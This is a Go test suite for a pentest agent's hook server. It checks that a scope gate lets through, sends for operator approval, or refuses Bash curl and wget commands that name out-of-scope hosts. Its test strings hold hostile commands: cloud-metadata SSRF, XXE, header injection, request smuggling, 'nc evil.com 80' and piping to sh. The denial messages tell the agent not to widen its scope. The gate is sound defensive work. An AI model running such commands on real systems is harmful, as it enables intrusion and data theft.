// These curl and wget commands run, wait for the operator's approval, or are
// refused.
func TestShellGateRequestPayloads(t *testing.T) {
	ws := mentionWorkspace(t, nil)
	ws.Proxies = []string{"127.0.0.1:8788"}
	for want, cmds := range map[string][]string{
		"run": {
			"curl -A 'Mozilla/5.0 Chrome/120.0.0.0' https://in.htb/",
			"curl --data-urlencode 'url=http://169.254.169.254/latest/' https://in.htb/",
			"curl -G --data-urlencode 'url=http://169.254.169.254/latest/' https://in.htb/fetch",
			"curl --json '{\"url\":\"http://169.254.169.254/\"}' https://in.htb/",
			`curl --json "{\"url\":\"http://169.254.169.254/\"}" https://in.htb/`,
			"curl 'https://in.htb?next=//evil.com:80/'",
		},
		"ask": {
			"curl -H 'Origin: https://evil.com' https://in.htb/",
			"curl -H \"Origin: https://evil.com\" https://in.htb/",
			"curl -H 'origin:https://evil.com' https://in.htb/",
			"curl -sI -H 'Origin: https://evil.com' -H 'Access-Control-Request-Method: PUT' -X OPTIONS https://in.htb/api",
			"curl -H 'Referer: https://evil.com/a' https://in.htb/",
			"curl -H 'X-Forwarded-For: 8.8.8.8' https://in.htb/",
			"curl -H 'X-Forwarded-Host: evil.com:80' https://in.htb/",
			"curl -H 'Forwarded: for=8.8.8.8;host=evil.com:443' https://in.htb/",
			"curl -H'Origin: https://evil.com' https://in.htb/",
			"curl -e https://evil.com/ https://in.htb/",
			"curl --referer https://evil.com/ https://in.htb/",
			"curl -b 'next=https://evil.com/' https://in.htb/",
			"curl -d 'next=https://evil.com/' https://in.htb/",
			"curl -dnext=https://evil.com/ https://in.htb/",
			"curl -skXPOST -d 'next=https://evil.com/' https://in.htb/",
			"curl -d 'ip=8.8.8.8' http://10.0.0.5:8080/ping",
			"curl --data-raw '@https://evil.com/' https://in.htb/",
			"curl --data-binary '<!ENTITY x SYSTEM \"http://169.254.169.254/latest/\">\n<a>&x;</a>' https://in.htb/",
			"curl -F 'url=https://evil.com/' https://in.htb/",
			"curl --form-string 'url=https://evil.com/;x' https://in.htb/",
			"curl 'https://in.htb/r?next=https://evil.com/'",
			"curl -s -o /dev/null -w '%{http_code}' 'https://in.htb/r?a=1&next=https://evil.com/%2e%2e'",
			"curl 'https://in.htb/r?next=https://evil.com/' 'https://in.htb/s?next=https://evil.com/'",
			"curl -s \\\n  -H 'Origin: https://evil.com' \\\n  https://in.htb/\n",
			"curl -d @https://evil.com/ https://in.htb/",
			"curl --data-urlencode a@https://evil.com/ https://in.htb/",
			"curl -F 'a=@https://evil.com/' https://in.htb/",
			"curl -F 'a=<https://evil.com/' https://in.htb/",
			"curl -F 'a=b;headers=@https://evil.com/' https://in.htb/",
			"curl -d $'next=https://evil.com/' https://in.htb/",
			"curl -d next=https://evil\\.com/ -e https://evil.com https://in.htb/",
			"curl -H 'Origin: https://evil.com' https://in.htb/ > out",
		},
		"refuse": {
			"curl --url 'https://in.htb/r?next=https://evil.com/'",
			"curl -H 'Host: in.htb' -H 'Origin: https://evil.com' http://10.0.0.5/",
			"wget --max-redirect=0 --header='Origin: https://evil.com' https://in.htb/",
			"wget -qO- --max-redirect 0 --header 'Origin: https://evil.com' https://in.htb/",
			"wget --max-redirect=0 --post-data 'next=https://evil.com/' https://in.htb/",
			"wget --max-redirect=0 --method=PUT --body-data='next=https://evil.com/' -U https://evil.com/ https://in.htb/",
			"wget --max-redirect=0 'https://in.htb/r?next=https://evil.com/'",
			"curl https://evil.com/",
			"curl -H 'Origin: https://in.htb' https://evil.com/",
			"curl 'https://evil.com/?next=https://in.htb/'",
			"curl 'https://in.htb/r?next=https://evil.com/' https://evil.com/",
			"curl -d 'next=https://evil.com/' https://in.htb/ evil.com",
			"curl -d 'next=https://evil.com/' in.htb",
			"curl -d x -d 'next=https://evil.com/'",
			"curl -H 'Host: evil.com' https://in.htb/",
			"curl -H 'host: evil.com' -H 'Origin: https://a.com' https://in.htb/",
			"wget --max-redirect=0 --header='Host: evil.com' https://in.htb/",
			"curl -L 'https://in.htb/r?next=https://evil.com/'",
			"curl -sL -d 'next=https://evil.com/' https://in.htb/",
			"curl --location -H 'Origin: https://evil.com' https://in.htb/",
			"curl --location-trusted -H 'Origin: https://evil.com' https://in.htb/",
			"curl --follow -H 'Origin: https://evil.com' https://in.htb/",
			"wget --header='Origin: https://evil.com' https://in.htb/",
			"wget --max-redirect=1 --header='Origin: https://evil.com' https://in.htb/",
			"wget --max-redirect= 0 --header='Origin: https://evil.com' https://in.htb/",
			"wget --max-redirect=0 --head='Origin: https://evil.com' https://in.htb/",
			"wget --max-redirect=0 -r -H --referer=https://evil.com/ https://in.htb/",
			"wget --max-redirect=0 -i urls.txt --referer=https://evil.com/ https://in.htb/",
			"wget --max-redirect=0 -e http_proxy=evil.com:80 --referer=https://in.htb/ https://in.htb/",
			"curl -x evil.com:3128 -H 'Origin: https://in.htb' https://in.htb/",
			"curl -x http://127.0.0.1:8788 -H 'Origin: https://evil.com' https://in.htb/",
			"curl --proxy=https://evil.com -d 'a=https://a.com' https://in.htb/",
			"curl --socks5 evil.com:1080 -d 'a=https://in.htb' https://in.htb/",
			"curl --resolve in.htb:443:8.8.8.8 -d a=b https://in.htb/",
			"curl --connect-to ::evil.com: -d a=b https://in.htb/",
			"curl --doh-url https://evil.com/ -d a=b https://in.htb/",
			"curl --request-target http://evil.com/ -d a=b https://in.htb/",
			"curl -K cfg -H 'Origin: https://evil.com' https://in.htb/",
			"curl -H @headers -H 'Origin: https://evil.com' https://in.htb/",
			"curl -T https://evil.com/ https://in.htb/",
			"curl -d a=b https://in.htb/ --next https://evil.com/",
			"curl -H 'Origin: https://evil.com' https://in.htb/ --next https://in.htb/",
			"curl -d 'next=https://evil.com/' https://in.htb/ -: https://in.htb/",
			"curl --dat 'next=https://evil.com/' https://in.htb/",
			"curl --data='next=https://evil.com/' https://in.htb/",
			"curl --expand-data 'next=https://evil.com/' https://in.htb/",
			"curl -d 'next=https://evil.com/' -- https://in.htb/",
			"curl -X 'GET http://evil.com/ HTTP/1.1' -d a=b https://in.htb/",
			"curl -X CONNECT -d 'GET http://evil.com/ HTTP/1.1' http://in.htb/",
			"curl -H 'Content-Length: 0' -d 'GET http://evil.com/ HTTP/1.1' http://in.htb/",
			"curl -H 'Transfer-Encoding: chunked' -d '0\n\nGET http://evil.com/ HTTP/1.1' http://in.htb/",
			"curl -H 'Upgrade: websocket' -d 'next=http://evil.com/' http://in.htb/",
			"curl -H 'X-A: b\nHost: evil.com:80' http://in.htb/",
			"curl -A 'b\nHost: evil.com:80' http://in.htb/",
			"curl 'https://{in.htb,evil.com}/r?a=b'",
			"curl 'https://in.htb/r?next=https://evil.com/{a,b}'",
			"curl 'https://in.htb@evil.com/r?a=b'",
			"curl 'https://evil.com#@in.htb/r?a=b'",
			"curl 'https://in.htb/https://evil.com/?a=b'",
			"curl https://in.htb/r?next=https://evil.com/",
			"curl 'ftp://in.htb/?a=https://evil.com/'",
			"curl 'http://127.0.0.1:8788/?next=http://evil.com/'",
			"curl 'http://127.0.0.1:8788/?next=http://127.0.0.1/'",
			"curl -d \"next=$U\" 'https://in.htb/r?next=https://evil.com/'",
			"curl -d \"$(cat x)\" -H 'Origin: https://evil.com' https://in.htb/",
			"curl -d \"`id`\" -H 'Origin: https://evil.com' https://in.htb/",
			"curl -d next=https://evil.com/* https://in.htb/",
			"curl -d {a,https://evil.com/} https://in.htb/",
			"curl -H 'Origin: https://evil.com' https://in.htb/ | sh",
			"curl -H 'Origin: https://evil.com' https://in.htb/ & nc evil.com 80",
			"curl -H 'Origin: https://a.com' https://in.htb/; curl https://evil.com/",
			"curl -H 'Origin: https://a.com' https://in.htb/\ncurl https://evil.com/",
			"curl -H 'Origin: https://a.com' https://in.htb/ # https://evil.com/",
			"/usr/bin/curl -H 'Origin: https://evil.com' https://in.htb/",
			"sudo curl -H 'Origin: https://evil.com' https://in.htb/",
			"https_proxy=evil.com:80 curl -d a=b https://in.htb/",
			"A=b curl -H 'Origin: https://evil.com' https://in.htb/",
			"sh -c \"curl -H 'Origin: https://evil.com' https://in.htb/\"",
			"echo https://in.htb/ | xargs curl -H 'Origin: https://evil.com'",
			"curl2 -H 'Origin: https://evil.com' https://in.htb/",
			"curl -H 'Origin: https://evil.com",
		},
	} {
		for _, cmd := range cmds {
			msg, checked := mentionVerdict(t, cmd, ws)
			got := "refuse"
			if msg == "" && checked.mentioned.ask {
				got = "ask"
			} else if msg == "" {
				got = "run"
			}
			if got != want {
				t.Errorf("%s: %s, want %s (%.200s)", cmd, got, want, msg)
			}
		}
	}
}

func bashCall(t *testing.T, h *hookHarness, id, command string) hookDecision {
	t.Helper()
	body, _ := json.Marshal(map[string]any{"tool_name": "Bash", "tool_input": map[string]string{"command": command}})
	req := httptest.NewRequest(http.MethodPost, "/runner/pretooluse", strings.NewReader(string(body)))
	req.Header.Set(scopeTokenHdr, h.r.HookToken(id))
	rec := httptest.NewRecorder()
	h.a.RunnerHookHandler().ServeHTTP(rec, req)
	var d hookDecision
	if err := json.Unmarshal(rec.Body.Bytes(), &d); err != nil {
		t.Errorf("%d %s", rec.Code, rec.Body.String())
	}
	return d
}

// mentionHarness is a hook server with mentionStore, a conversation and an
// audit log.
func mentionHarness(t *testing.T, opts ...Option) (h *hookHarness, id, dir string) {
	t.Helper()
	t.Setenv("HOME", t.TempDir())
	dir = t.TempDir()
	log, err := audit.Open(audit.Options{
		Dir:       dir,
		Resource:  audit.Resource{ServiceVersion: schematest.ServiceVersion, InstanceID: schematest.InstanceID, EngagementID: 7},
		Heartbeat: time.Hour,
	})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { log.Close() })
	h = newHookHarness(t, append([]Option{WithAudit(log)}, opts...)...)
	h.a.store = mentionStore
	h.r.shell = ShellConfig{Enabled: true, Capture: true}
	conv, err := h.a.chat.Create(CreateConversationRequest{})
	if err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(h.r.dataDir, chatWorkspacesDir, conv.ID), 0o700); err != nil {
		t.Fatal(err)
	}
	return h, conv.ID, dir
}

func TestReplaceLocal(t *testing.T) {
	for s, want := range map[string]string{
		"127.0.0.1":                       "h",
		" 127.0.0.1, 10.0.0.1, localhost": " h, 10.0.0.1, h",
		"http://[::1]:80/ [fe80::1]":      "http://h:80/ h",
		"http://[::ffff:7f00:1]/":         "http://h/",
		"http://[::ffff:808:808]/":        "http://[::ffff:808:808]/",
		"http://[fd00:ec2::254]/":         "http://h/",
		"http://[fd00:ec2::255]/":         "http://[fd00:ec2::255]/",
		"u=169.254.1.2&v=169.253.1.2":     "u=h&v=169.253.1.2",
		"0x7f.1 2130706433 134744072":     "h h 134744072",
		"127.0.0.1:80:90 127.0.0.1:x":     "127.0.0.1:80:90 127.0.0.1:x",
		"a127.0.0.1 127.0.0.1a":           "a127.0.0.1 127.0.0.1a",
		"127.0.0.1é é127.0.0.1":           "127.0.0.1é é127.0.0.1",
		"0177.0.0.1 0.0.0.0 LOCALHOST":    "0177.0.0.1 0.0.0.0 LOCALHOST",
		"[::1%25eth0]":                    "[::1%25eth0]",
		"127.0.0.1 a@b":                   "127.0.0.1 a@b",
		"a=127.0.0.1&b=2 127.0.0.1&amp;b": "a=127.0.0.1&b=2 127.0.0.1&amp;b",
		"a=127.0.0.1&b=2":                 "a=h&b=2",
		"127.0.0.1:65535 127.0.0.1:65536": "h:65535 127.0.0.1:65536",
	} {
		if got := replaceLocal(s, "h"); got != want {
			t.Errorf("%q: %q, want %q", s, got, want)
		}
	}
}

func TestMentionsAreAudited(t *testing.T) {
	h, id, dir := mentionHarness(t)
	for _, cmd := range []string{
		"curl http://in.htb/",
		"echo 'http://evil.com/'",
		`curl -d '{"u":"http://in.htb","b":["http://in.htb/a","x"]}' http://in.htb/`,
		"curl -d 'password=hunter2&u=http://169.254.169.254/&v=http://localhost/' http://in.htb/ http://10.0.0.5/",
	} {
		if d := bashCall(t, h, id, cmd); d.Decision != "allow" {
			t.Errorf("%s: %+v", cmd, d)
		}
	}
	lines := schematest.ReadLines(t, filepath.Join(dir, "agent.jsonl"), 1)
	if line := string(lines[0]); !strings.Contains(line, id) || strings.Contains(line, "hunter2") {
		t.Errorf("the record lacks the conversation or holds the call's input: %s", line)
	}
	lines[0] = []byte(strings.ReplaceAll(string(lines[0]), id, "0f6f2c7e-8f8c-4d1e-9a51-3c1d5b7f9a10"))
	schematest.Check(t, audit.EventScopeMention, lines)
}

func TestMentionedHostNeedsApproval(t *testing.T) {
	const cmd = "curl -H 'Origin: https://evil.com' 'http://in.htb/f?u=http://127.0.0.1/'"
	h, id, dir := mentionHarness(t)
	rule := func(action string) []InterceptRule {
		return []InterceptRule{{ID: "r1", Pattern: "Bash", Scope: "tool_name", Action: action, Description: "mine", Enabled: true}}
	}
	call := func(rules []InterceptRule, decision string) (hookDecision, *Approval) {
		t.Helper()
		if err := h.a.files.WriteJSON(interceptRulesPath, rules); err != nil {
			t.Fatal(err)
		}
		done := make(chan hookDecision, 1)
		go func() { done <- bashCall(t, h, id, cmd) }()
		var ap *Approval
		var d hookDecision
		waitFor(t, func() bool {
			select {
			case d = <-done:
				return true
			default:
			}
			list, _ := h.a.loadApprovals()
			if k := slices.IndexFunc(list, func(ap Approval) bool { return ap.Status == "pending" && h.a.approvals.call(ap.ID) != nil }); k >= 0 {
				ap = &list[k]
			}
			return ap != nil
		})
		if ap == nil {
			return d, nil
		}
		req := httptest.NewRequest(http.MethodPost, "/api/approvals/"+ap.ID+"/decide", strings.NewReader(`{"action":"`+decision+`"}`))
		req.SetPathValue("id", ap.ID)
		h.a.handleDecideApproval(httptest.NewRecorder(), req)
		return <-done, ap
	}

	for _, c := range []struct {
		rules    []InterceptRule
		decision string
		rule     string
	}{
		{[]InterceptRule{}, "approve", "scope-mention"},
		{rule("allow"), "approve", "scope-mention"},
		{rule("ask"), "approve", "r1"},
		{[]InterceptRule{}, "deny", "scope-mention"},
	} {
		d, ap := call(c.rules, c.decision)
		if ap == nil {
			t.Fatalf("rules %+v: not asked, %+v", c.rules, d)
		}
		if ap.RuleID != c.rule || !slices.Equal(ap.Mentions, []string{"evil.com", "127.0.0.1"}) || !slices.Equal(ap.SentTo, []string{"in.htb"}) {
			t.Errorf("rules %+v: asked with %+v", c.rules, ap)
		}
		if (d.Decision == "allow") != (c.decision == "approve") {
			t.Errorf("%s: %+v", c.decision, d)
		}
		if c.decision == "deny" && !strings.Contains(d.Reason, "Do not add evil.com, 127.0.0.1 to the scope for that") {
			t.Errorf("denied with %q", d.Reason)
		}
	}
	if d, ap := call(rule("deny"), "approve"); ap != nil || d.Decision != "deny" {
		t.Errorf("a deny rule lets the operator be asked: %+v", d)
	}
	lines := schematest.ReadLines(t, filepath.Join(dir, "agent.jsonl"), 3)
	if len(lines) != 3 || strings.Count(string(slices.Concat(lines...)), `"artex.scope_mention.decision":"approved"`) != 3 {
		t.Errorf("%d records: %s", len(lines), slices.Concat(lines...))
	}
}

func TestMentionedHostNobodyApproves(t *testing.T) {
	h, id, _ := mentionHarness(t, WithApprovalTimeout(50*time.Millisecond))
	d := bashCall(t, h, id, "curl -H 'Origin: https://evil.com' http://in.htb/")
	for _, want := range []string{
		"No operator decision within 50ms", "It waited because of the scope check", "names evil.com, outside the scope, to in.htb", "Do not add evil.com to the scope", "go on with other work",
	} {
		if d.Decision != "deny" || !strings.Contains(d.Reason, want) {
			t.Errorf("%+v does not say %q", d, want)
		}
	}
	body, _ := json.Marshal(map[string]any{"tool_name": captureTool, "tool_input": map[string]string{"command": "curl -H 'Origin: https://evil.com' http://in.htb/"}})
	var call toolCall
	if err := json.Unmarshal(body, &call); err != nil {
		t.Fatal(err)
	}
	call.Conversation = id
	d, err := h.a.checkToolCall(t.Context(), h.r, call)
	if err != nil || d.Decision != "deny" || !strings.Contains(d.Reason, "with the Bash tool") {
		t.Errorf("capture_command_output: %+v %v", d, err)
	}
}
